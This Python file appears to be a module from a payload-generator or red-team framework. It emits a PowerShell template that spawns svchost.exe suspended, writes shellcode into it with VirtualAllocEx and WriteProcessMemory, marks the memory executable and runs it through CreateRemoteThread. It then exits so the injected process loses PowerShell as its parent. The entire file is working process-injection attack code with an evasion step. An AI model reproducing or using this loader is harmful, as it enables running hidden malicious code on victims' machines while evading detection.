from string import Template

class spawnandinject:
    def __init__(self, arguments):
        self.memoryPermission = '0x20'
        self.target = 'C:\\\\windows\\\\system32\\\\svchost.exe'
        if 'perm' in arguments:
            if arguments['perm'] == 'rwx':
                self.memoryPermission = '0x40'
        if 'target' in arguments:
            self.target = arguments['target'].replace('\\','\\\\')

    def imports(self) -> list[str]:
        return []

    def compilerOptions(self) -> list[str]:
        return []
    
    def codeblocks(self) -> str:
        return """
"""

    def template(self) -> str:
        return Template("""
    {transformers}

    $startupInformationType =  $assemblies | Get-Type 'System.dll' 'Microsoft.Win32.NativeMethods+STARTUPINFO'
    $processInformationType =  $assemblies | Get-Type 'System.dll' 'Microsoft.Win32.SafeNativeMethods+PROCESS_INFORMATION'
    $startupInformation = $startupInformationType.GetConstructors().Invoke($null)
    $processInformation = $processInformationType.GetConstructors().Invoke($null)
    $CreateProcess = $nativeMethodsType.GetMethod("CreateProcess")
    $cmd = [System.Text.StringBuilder]::new("$target")
    $result = $CreateProcess.Invoke($null, @($null, $cmd, $null, $null, $false, 0x4, [IntPtr]::Zero, $null, $startupInformation, $processInformation))

    # Obtain the required handles from the PROCESS_INFORMATION structure
    $hProcess = $processInformation.hProcess

    $address = {VirtualAllocEx}($hProcess, [IntPtr]::Zero, $shellcode.Length, 0x3000, 0x4)
    {WriteProcessMemory}($hProcess, $address, $shellcode, $shellcode.Length, [IntPtr]::Zero)
    $oldProtect = [uint32]0
    $result = {VirtualProtectEx}($hProcess, $address, $shellcode.Length, $memoryPermission, [ref]$oldProtect)

    $thread = {CreateRemoteThread}($hProcess, 0, [IntPtr]::Zero, $address, [IntPtr]::Zero, 0, [IntPtr]::Zero)
    {WaitForSingleObject}($thread, 500)
    {CloseHandle}($thread)

    # Close powershell to remove it as the parent of svchost.exe
    exit
""").safe_substitute(target=self.target, memoryPermission=self.memoryPermission)